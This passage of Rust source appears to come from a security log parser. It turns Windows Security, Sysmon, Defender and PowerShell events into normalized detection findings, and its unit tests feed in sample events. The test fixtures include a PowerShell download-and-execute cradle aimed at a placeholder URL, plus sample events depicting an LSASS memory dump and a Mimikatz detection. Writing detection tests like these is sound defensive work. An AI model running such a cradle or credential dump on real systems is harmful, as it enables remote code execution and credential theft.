                or_process(&image),
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = pipe;
        }
        19 => return Some(wmi_reading(event, "event filter")),
        20 => return Some(wmi_reading(event, "event consumer")),
        21 => return Some(wmi_reading(event, "consumer bound to a filter")),
        22 => {
            let query = event.field("QueryName");
            r.class_uid = DNS_ACTIVITY;
            r.activity_name = "Query".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "{} on {} looked up {query}",
                or_process(&image),
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = query;
        }
        23 | 26 => return Some(sysmon_file_deleted(event)),
        24 => {
            r.class_uid = 0;
            r.class_name = "Clipboard Activity".to_owned();
            r.activity_name = "Update".to_owned();
            r.severity = OcsfSeverity::Informational;
            r.message = format!(
                "{} changed the clipboard on {}",
                or_process(&image),
                event.host()
            );
            r.process = proc_path(image);
        }
        25 => {
            let kind = event.field("Type");
            let suffix = if kind.is_empty() {
                String::new()
            } else {
                format!(" ({kind})")
            };
            r.class_uid = PROCESS_ACTIVITY;
            r.activity_name = "Tamper".to_owned();
            r.severity = OcsfSeverity::Medium;
            r.message = format!(
                "A process image was tampered with on {}: {image}{suffix}",
                event.host()
            );
            r.process = proc_path(image);
        }
        27 => return Some(sysmon_file_blocked(event, "an executable")),
        28 => return Some(sysmon_file_blocked(event, "shredding")),
        29 => {
            let target = event.field("TargetFilename");
            r.class_uid = FILE_ACTIVITY;
            r.activity_name = "Create".to_owned();
            r.severity = OcsfSeverity::Low;
            r.message = format!(
                "{} wrote an executable on {}: {target}",
                or_process(&image),
                event.host()
            );
            r.process = proc_path(image);
            r.target_resource = target;
        }
        _ => return None,
    }
    Some(r)
}

fn read_sysmon(event: &WindowsEvent<'_>) -> Option<WindowsEventReading> {
    let image = event.field("Image");
    let r = sysmon_base(event);
    match event.record.event_id {
        1..=10 => read_sysmon_low(event, image, r),
        _ => read_sysmon_high(event, image, r),
    }
}

// ---------------------------------------------------------------- Defender

#[derive(Clone, Copy)]
enum DefenderDetectionKind {
    Found,
    Acted,
    Failed,
    Behavior,
}

fn defender_detection(
    event: &WindowsEvent<'_>,
    kind: DefenderDetectionKind,
) -> WindowsEventReading {
    let threat = event.field("Threat Name");
    let path = defender_path(&event.field("Path"));
    let severity_name = js_lower(&event.field("Severity Name"));
    let action = event.field("Action Name");
    let user = event.field("Detection User");
    let base = defender_severity(&severity_name);
    let severity = match kind {
        DefenderDetectionKind::Failed => OcsfSeverity::Critical,
        DefenderDetectionKind::Acted => OcsfSeverity::Medium,
        DefenderDetectionKind::Found | DefenderDetectionKind::Behavior => base,
    };
    let what = if threat.is_empty() {
        "A threat"
    } else {
        threat.as_str()
    };
    let message = match kind {
        DefenderDetectionKind::Found => {
            if path.is_empty() {
                format!("Microsoft Defender found {what} on {}", event.host())
            } else {
                format!(
                    "Microsoft Defender found {what} on {} in {path}",
                    event.host()
                )
            }
        }
        DefenderDetectionKind::Acted => {
            if action.is_empty() {
                format!("Microsoft Defender acted on {what} on {}", event.host())
            } else {
                format!(
                    "Microsoft Defender acted on {what} on {}: {action}",
                    event.host()
                )
            }
        }
        DefenderDetectionKind::Failed => {
            if action.is_empty() {
                format!(
                    "Microsoft Defender could not act on {what} on {}",
                    event.host()
                )
            } else {
                format!(
                    "Microsoft Defender could not act on {what} on {}: {action}",
                    event.host()
                )
            }
        }
        DefenderDetectionKind::Behavior => {
            if threat.is_empty() {
                format!(
                    "Microsoft Defender found suspicious behavior on {}",
                    event.host()
                )
            } else {
                format!(
                    "Microsoft Defender found suspicious behavior on {}: {threat}",
                    event.host()
                )
            }
        }
    };
    let status_name = match kind {
        DefenderDetectionKind::Acted => "Remediated",
        DefenderDetectionKind::Failed => "Failure",
        DefenderDetectionKind::Found | DefenderDetectionKind::Behavior => "Detected",
    };
    WindowsEventReading {
        class_uid: DETECTION_FINDING,
        activity_name: "Create".to_owned(),
        status_name: status_name.to_owned(),
        severity,
        message,
        rule_name: if threat.is_empty() {
            "Microsoft Defender detection".to_owned()
        } else {
            threat
        },
        principal_user: user,
        principal_host: event.computer.to_owned(),
        target_resource: path,
        process: proc_path(event.field("Process Name")),
        ..WindowsEventReading::default()
    }
}

fn defender_protection(event: &WindowsEvent<'_>, what: &str) -> WindowsEventReading {
    WindowsEventReading {
        class_uid: DETECTION_FINDING,
        activity_name: "Create".to_owned(),
        status_name: "Detected".to_owned(),
        severity: OcsfSeverity::High,
        message: format!("Microsoft Defender {what} on {}", event.host()),
        rule_name: format!("Microsoft Defender {what}"),
        principal_host: event.computer.to_owned(),
        mitre_tactics: vec!["TA0112".to_owned()],
        mitre_techniques: vec!["T1685".to_owned()],
        ..WindowsEventReading::default()
    }
}

fn defender_configuration_changed(event: &WindowsEvent<'_>) -> WindowsEventReading {
    let setting = event.first_field(&["New Value", "Feature Name"]);
    let suffix = if setting.is_empty() {
        String::new()
    } else {
        format!(": {}", cut_text(&setting, 300))
    };
    WindowsEventReading {
        class_uid: DETECTION_FINDING,
        activity_name: "Create".to_owned(),
        status_name: "Detected".to_owned(),
        severity: OcsfSeverity::Medium,
        message: format!(
            "Microsoft Defender's configuration changed on {}{suffix}",
            event.host()
        ),
        rule_name: "Microsoft Defender configuration changed".to_owned(),
        principal_host: event.computer.to_owned(),
        target_resource: setting,
        ..WindowsEventReading::default()
    }
}

fn defender_attack_surface(event: &WindowsEvent<'_>, blocked: bool) -> WindowsEventReading {
    let path = event.first_field(&["Path", "Process Name"]);
    let proc_name = event.field("Process Name");
    let suffix = if path.is_empty() {
        String::new()
    } else {
        format!(": {path}")
    };
    WindowsEventReading {
        class_uid: DETECTION_FINDING,
        activity_name: "Create".to_owned(),
        status_name: if blocked { "Blocked" } else { "Detected" }.to_owned(),
        severity: if blocked {
            OcsfSeverity::Medium
        } else {
            OcsfSeverity::Low
        },
        message: format!(
            "Microsoft Defender {} {} on {}{suffix}",
            if blocked {
                "blocked"
            } else {
                "would have blocked"
            },
            or_process(&proc_name),
            event.host()
        ),
        rule_name: "Microsoft Defender attack surface reduction".to_owned(),
        principal_user: event.field("User"),
        principal_host: event.computer.to_owned(),
        process: proc_path(proc_name),
        target_resource: path,
        ..WindowsEventReading::default()
    }
}

// ---------------------------------------------------------------- PowerShell

fn suspicious_script_block(event: &WindowsEvent<'_>) -> Option<WindowsEventReading> {
    let level = js_lower(js_trim(&event.record.level));
    if level != "warning" && level != "3" {
        return None;
    }
    let path = event.field("Path");
    let from = if path.is_empty() {
        String::new()
    } else {
        format!(" from {path}")
    };
    Some(WindowsEventReading {
        class_uid: SCRIPT_ACTIVITY,
        activity_name: "Execute".to_owned(),
        status_name: "Success".to_owned(),
        severity: OcsfSeverity::Medium,
        message: format!(
            "PowerShell ran a script block it flagged as suspicious on {}{from}",
            event.host()
        ),
        principal_host: event.computer.to_owned(),
        process: Some(ProcessReading {
            name: "powershell.exe".to_owned(),
            ..ProcessReading::default()
        }),
        target_resource: path,
        mitre_tactics: vec!["TA0002".to_owned()],
        mitre_techniques: vec!["T1059.001".to_owned()],
        ..WindowsEventReading::default()
    })
}

fn dispatch_windows_event(
    provider_key: &str,
    event: &WindowsEvent<'_>,
) -> Option<WindowsEventReading> {
    match provider_key {
        "microsoft-windows-security-auditing" => match event.record.event_id {
            4624 => sign_in_success(event),
            4625 => Some(sign_in_failure(event)),
            4647 => signed_out(event),
            4648 => explicit_credentials(event),
            4662 => directory::directory_copied(event),
            4688 => Some(process_created(event)),
            4697 => Some(service_installed(event)),
            4698 => Some(scheduled_task(event, "Create", "created")),
            4699 => Some(scheduled_task(event, "Delete", "deleted")),
            4700 => Some(scheduled_task(event, "Enable", "enabled")),
            4701 => Some(scheduled_task(event, "Disable", "disabled")),
            4702 => Some(scheduled_task(event, "Update", "updated")),
            4706 => Some(directory::trust_changed(event, "Create", "added")),
            4707 => Some(directory::trust_changed(event, "Delete", "removed")),
            4716 => Some(directory::trust_changed(event, "Update", "changed")),
            4719 => Some(audit_policy_changed(event)),
            4720 => Some(account_changed(
                event,
                "Create",
                "created",
                OcsfSeverity::Low,
            )),
            4722 => Some(account_changed(
                event,
                "Enable",
                "enabled",
                OcsfSeverity::Informational,
            )),
            4723 => Some(account_changed(
                event,
                "Password Change",
                "had its password changed",
                OcsfSeverity::Informational,
            )),
            4724 => Some(account_changed(
                event,
                "Password Reset",
                "had its password reset",
                OcsfSeverity::Low,
            )),
            4725 => Some(account_changed(
                event,
                "Disable",
                "disabled",
                OcsfSeverity::Low,
            )),
            4726 => Some(account_changed(
                event,
                "Delete",
                "deleted",
                OcsfSeverity::Low,
            )),
            4728 | 4732 | 4756 => Some(group_membership(event, true)),
            4729 | 4733 | 4757 => Some(group_membership(event, false)),
            4739 => Some(directory::account_policy_changed(event)),
            4740 => Some(account_locked_out(event)),
            4767 => Some(account_changed(
                event,
                "Unlock",
                "unlocked",
                OcsfSeverity::Informational,
            )),
            4769 => directory::crackable_ticket(event),
            4771 => Some(kerberos_failure(event)),
            4781 => Some(account_changed(
                event,
                "Rename",
                "renamed",
                OcsfSeverity::Low,
            )),
            5136 => directory::group_policy_changed(event, "Update", "changed"),
            5137 => directory::group_policy_changed(event, "Create", "created"),
            5141 => directory::group_policy_changed(event, "Delete", "deleted"),
            _ => None,
        },
        "microsoft-windows-eventlog" => match event.record.event_id {
            1102 => Some(log_cleared(event, "Security")),
            104 => Some(log_cleared(event, "System")),
            _ => None,
        },
        "service control manager" => match event.record.event_id {
            7045 => Some(service_installed(event)),
            7040 => service_disabled(event),
            _ => None,
        },
        "microsoft-windows-sysmon" => read_sysmon(event),
        "microsoft-windows-windows defender" => match event.record.event_id {
            1006 | 1116 => Some(defender_detection(event, DefenderDetectionKind::Found)),
            1007 | 1117 => Some(defender_detection(event, DefenderDetectionKind::Acted)),
            1008 | 1118 | 1119 => Some(defender_detection(event, DefenderDetectionKind::Failed)),
            1015 => Some(defender_detection(event, DefenderDetectionKind::Behavior)),
            5001 => Some(defender_protection(
                event,
                "real-time protection turned off",
            )),
            5010 => Some(defender_protection(
                event,
                "scanning for spyware turned off",
            )),
            5012 => Some(defender_protection(
                event,
                "scanning for viruses turned off",
            )),
            5007 => Some(defender_configuration_changed(event)),
            1121 => Some(defender_attack_surface(event, true)),
            1122 => Some(defender_attack_surface(event, false)),
            _ => None,
        },
        "microsoft-windows-powershell" => match event.record.event_id {
            4104 => suspicious_script_block(event),
            _ => None,
        },
        _ => None,
    }
}

// ---------- prefilter groups ----------

/// `logonTypeMarkers`: lowercase markers matching a 4624 `LogonType` in OTLP, JSON, and XML.
pub fn logon_type_markers(logon_type: &str) -> [String; 10] {
    [
        format!("\"key\":\"logontype\",\"value\":{{\"stringvalue\":\"{logon_type}\""),
        format!("\"key\":\"logontype\",\"value\":{{\"string_value\":\"{logon_type}\""),
        format!("\"logontype\":\"{logon_type}\""),
        format!("\"logontype\": \"{logon_type}\""),
        format!("\"logontype\":{logon_type},"),
        format!("\"logontype\":{logon_type}}}"),
        format!("\"logontype\": {logon_type},"),
        format!("\"logontype\": {logon_type}}}"),
        format!("name='logontype'>{logon_type}<"),
        format!("name=\"logontype\">{logon_type}<"),
    ]
}

/// The events of the Security log that are read whatever they hold.
const SECURITY_IDS: &[&str] = &[
    "4625", "4647", "4648", "4688", "4697", "4698", "4699", "4700", "4701", "4702", "4706", "4707",
    "4716", "4719", "4720", "4722", "4723", "4724", "4725", "4726", "4728", "4729", "4732", "4733",
    "4739", "4740", "4756", "4757", "4767", "4771", "4781",
];
const EVENT_LOG_IDS: &[&str] = &["104", "1102"];
const SCM_IDS: &[&str] = &["7040", "7045"];
const DEFENDER_IDS: &[&str] = &[
    "1006", "1007", "1008", "1015", "1116", "1117", "1118", "1119", "1121", "1122", "5001", "5007",
    "5010", "5012",
];
const POWERSHELL_IDS: &[&str] = &["4104"];

fn owned_words(list: &[&str]) -> Vec<String> {
    list.iter().map(|s| (*s).to_owned()).collect()
}

/// Prefilter groups for all Windows event providers (`WINDOWS_PREFILTER_GROUPS`).
pub fn windows_prefilter_groups() -> Vec<SecurityLogPrefilterGroup> {
    let sec = js_lower(windows_providers::SECURITY_AUDITING);
    let sysmon = js_lower(windows_providers::SYSMON);
    vec![
        SecurityLogPrefilterGroup {
            requires: sec.clone(),
            any_of: owned_words(SECURITY_IDS),
            ..SecurityLogPrefilterGroup::default()
        },
        SecurityLogPrefilterGroup {
            requires: sec.clone(),
            any_of: vec!["4624".to_owned()],
            none_of: NOISY_LOGON_TYPES
                .iter()
                .flat_map(|lt| logon_type_markers(lt))
                .collect(),
            ..SecurityLogPrefilterGroup::default()
        },
        // Among a domain controller's busiest events: of the uses of the directory the copies of
        // its secrets, of the service tickets those in RC4, and neither of a computer, which ends
        // in `$`.
        SecurityLogPrefilterGroup {
            requires: sec.clone(),
            requires_any_of: owned_words(&["4662", "4769"]),
            any_of: vec![
                directory::COPY_SECRETS_RIGHT.to_owned(),
                format!("\"{}\"", directory::RC4_TICKET),
                format!(">{}<", directory::RC4_TICKET),
            ],
            none_of: owned_words(&["$\"", "$<"]),
            ..SecurityLogPrefilterGroup::default()
        },
        SecurityLogPrefilterGroup {
            requires: sec,
            requires_any_of: owned_words(&["5136", "5137", "5141"]),
            any_of: vec![
                js_lower(directory::GROUP_POLICY_CLASS),
                js_lower(directory::GROUP_POLICY_LINKS),
            ],
            ..SecurityLogPrefilterGroup::default()
        },
        SecurityLogPrefilterGroup {
            requires: js_lower(windows_providers::EVENT_LOG),
            any_of: owned_words(EVENT_LOG_IDS),
            ..SecurityLogPrefilterGroup::default()
        },
        SecurityLogPrefilterGroup {
            requires: js_lower(windows_providers::SERVICE_CONTROL_MANAGER),
            any_of: owned_words(SCM_IDS),
            ..SecurityLogPrefilterGroup::default()
        },
        SecurityLogPrefilterGroup {
            requires: sysmon.clone(),
            any_of: vec![sysmon],
            ..SecurityLogPrefilterGroup::default()
        },
        SecurityLogPrefilterGroup {
            requires: js_lower(windows_providers::DEFENDER),
            any_of: owned_words(DEFENDER_IDS),
            ..SecurityLogPrefilterGroup::default()
        },
        SecurityLogPrefilterGroup {
            requires: js_lower(windows_providers::POWER_SHELL),
            any_of: owned_words(POWERSHELL_IDS),
            ..SecurityLogPrefilterGroup::default()
        },
    ]
}

/// `WindowsEventLogParser.parse`.
pub fn parse(line: &SecurityLogLine) -> Vec<NormalizedEvent> {
    let Some(record) = read_windows_event_record(&line.body) else {
        return Vec::new();
    };
    let provider_key = js_lower(js_trim(&record.provider));
    let computer = if record.computer.is_empty() {
        read_log_host(line)
    } else {
        record.computer.clone()
    };
    let event = WindowsEvent {
        record: &record,
        computer: &computer,
    };
    let Some(mut reading) = dispatch_windows_event(&provider_key, &event) else {
        return Vec::new();
    };
    if reading.status_name == "Success" && was_refused(&record) {
        reading.status_name = "Failure".to_owned();
        reading.message = format!("Refused: {}", reading.message);
    }

    let mut attributes = Map::new();
    attributes.insert(
        "EventID".to_owned(),
        Value::String(record.event_id.to_string()),
    );
    attributes.insert(
        "Provider_Name".to_owned(),
        Value::String(record.provider.clone()),
    );
    if !record.channel.is_empty() {
        attributes.insert("Channel".to_owned(), Value::String(record.channel.clone()));
    }
    if !record.computer.is_empty() {
        attributes.insert(
            "Computer".to_owned(),
            Value::String(record.computer.clone()),
        );
    }
    if !record.record_id.is_empty() {
        attributes.insert(
            "EventRecordID".to_owned(),
            Value::String(record.record_id.clone()),
        );
    }
    if !record.level.is_empty() {
        attributes.insert("Level".to_owned(), Value::String(record.level.clone()));
    }
    if !record.keywords.is_empty() {
        attributes.insert(
            "Keywords".to_owned(),
            Value::String(cut_text(&record.keywords, 255)),
        );
    }
    if !record.user_sid.is_empty() {
        attributes.insert("UserID".to_owned(), Value::String(record.user_sid.clone()));
    }
    for (name, val) in &record.data {
        attributes
            .entry(name.clone())
            .or_insert_with(|| Value::String(val.clone()));
    }

    let event_uid = if !record.record_id.is_empty() && !record.computer.is_empty() {
        let ch = if record.channel.is_empty() {
            provider_key.as_str()
        } else {
            record.channel.as_str()
        };
        format!("windows:{}:{ch}:{}", record.computer, record.record_id)
    } else {
        String::new()
    };

    let mut input = LogSecurityEventInput::new(
        line,
        SecurityLogFormat::WindowsEvents,
        reading.class_uid,
        reading.severity,
    );
    input.class_name = reading.class_name;
    input.activity_name = reading.activity_name;
    input.status_name = reading.status_name;
    input.message = reading.message;
    input.time = record.time;
    input.rule_name = reading.rule_name;
    input.event_uid = event_uid;
    input.principal_user = reading.principal_user;
    input.principal_host = reading.principal_host;
    input.principal_ip = reading.principal_ip;
    input.principal_process = reading.principal_process;
    input.process = reading.process;
    input.parent_process = reading.parent_process;
    input.target_user = reading.target_user;
    input.target_host = reading.target_host;
    input.target_ip = reading.target_ip;
    input.target_port = reading.target_port;
    input.target_resource = reading.target_resource;
    input.attributes = attributes;
    input.mitre_tactics = reading.mitre_tactics;
    input.mitre_techniques = reading.mitre_techniques;

    vec![build_log_security_event(input)]
}

#[cfg(test)]
mod tests {
    use super::*;
    use chrono::Utc;

    fn line(body: &str) -> SecurityLogLine {
        SecurityLogLine {
            body: body.to_owned(),
            time: Utc::now(),
            ..SecurityLogLine::default()
        }
    }

    #[test]
    fn parses_4625_example_4624_rdp_sysmon_10_lsass_defender_and_powershell() {
        let failed = parse(&line(SecurityLogFormat::WindowsEvents.example()));
        assert_eq!(failed.len(), 1);
        assert_eq!(failed[0].class_uid, AUTHENTICATION);
        assert_eq!(failed[0].principal_user, "alice");
        assert_eq!(failed[0].principal_ip, "203.0.113.7");
        assert!(failed[0].message.contains("wrong password"));

        // 4624 network logon type 3 is skipped; RDP type 10 is kept.
        let net_logon = r#"{"EventID":4624,"ProviderName":"Microsoft-Windows-Security-Auditing","Computer":"DC01","TargetUserName":"alice","LogonType":"3"}"#;
        assert!(parse(&line(net_logon)).is_empty());

        let rdp_logon = r#"{"EventID":4624,"ProviderName":"Microsoft-Windows-Security-Auditing","Computer":"DC01","TargetUserName":"alice","TargetDomainName":"CORP","LogonType":"10","IpAddress":"198.51.100.15"}"#;
        let rdp = parse(&line(rdp_logon));
        assert_eq!(rdp.len(), 1);
        assert!(rdp[0].message.contains("over Remote Desktop"));

        // Sysmon 10 opening lsass.exe is Medium.
        let lsass = r#"{"EventID":10,"ProviderName":"Microsoft-Windows-Sysmon","Computer":"WKSTN-1","SourceImage":"C:\\Temp\\dump.exe","TargetImage":"C:\\Windows\\System32\\lsass.exe","GrantedAccess":"0x1010","SourceUser":"CORP\\bob"}"#;
        let lsass_ev = parse(&line(lsass));
        assert_eq!(lsass_ev.len(), 1);
        assert_eq!(lsass_ev[0].severity_name, "Medium");
        assert_eq!(lsass_ev[0].principal_process, "dump.exe");

        // Defender 1116 detection.
        let def = r#"{"EventID":1116,"ProviderName":"Microsoft-Windows-Windows Defender","Computer":"WKSTN-1","EventData":{"Threat Name":"Trojan:Win32/Mimikatz","Severity Name":"Severe","Path":"file:_C:\\Temp\\mimi.exe"}}"#;
        let def_ev = parse(&line(def));
        assert_eq!(def_ev.len(), 1);
        assert_eq!(def_ev[0].severity_name, "Critical");
        assert_eq!(def_ev[0].target_resource, r"C:\Temp\mimi.exe");

        // PowerShell 4104 warning is kept, info is skipped.
        let ps_warn = r#"{"EventID":4104,"ProviderName":"Microsoft-Windows-PowerShell","Computer":"WKSTN-1","Level":"Warning","ScriptBlockText":"IEX (New-Object Net.WebClient).DownloadString('http://x')"}"#;
        let ps_ev = parse(&line(ps_warn));
        assert_eq!(ps_ev.len(), 1);
        assert_eq!(ps_ev[0].class_uid, SCRIPT_ACTIVITY);
        assert_eq!(ps_ev[0].process_name, "powershell.exe");

        let ps_info = r#"{"EventID":4104,"ProviderName":"Microsoft-Windows-PowerShell","Computer":"WKSTN-1","Level":"Information","ScriptBlockText":"Get-Date"}"#;
        assert!(parse(&line(ps_info)).is_empty());
    }
}
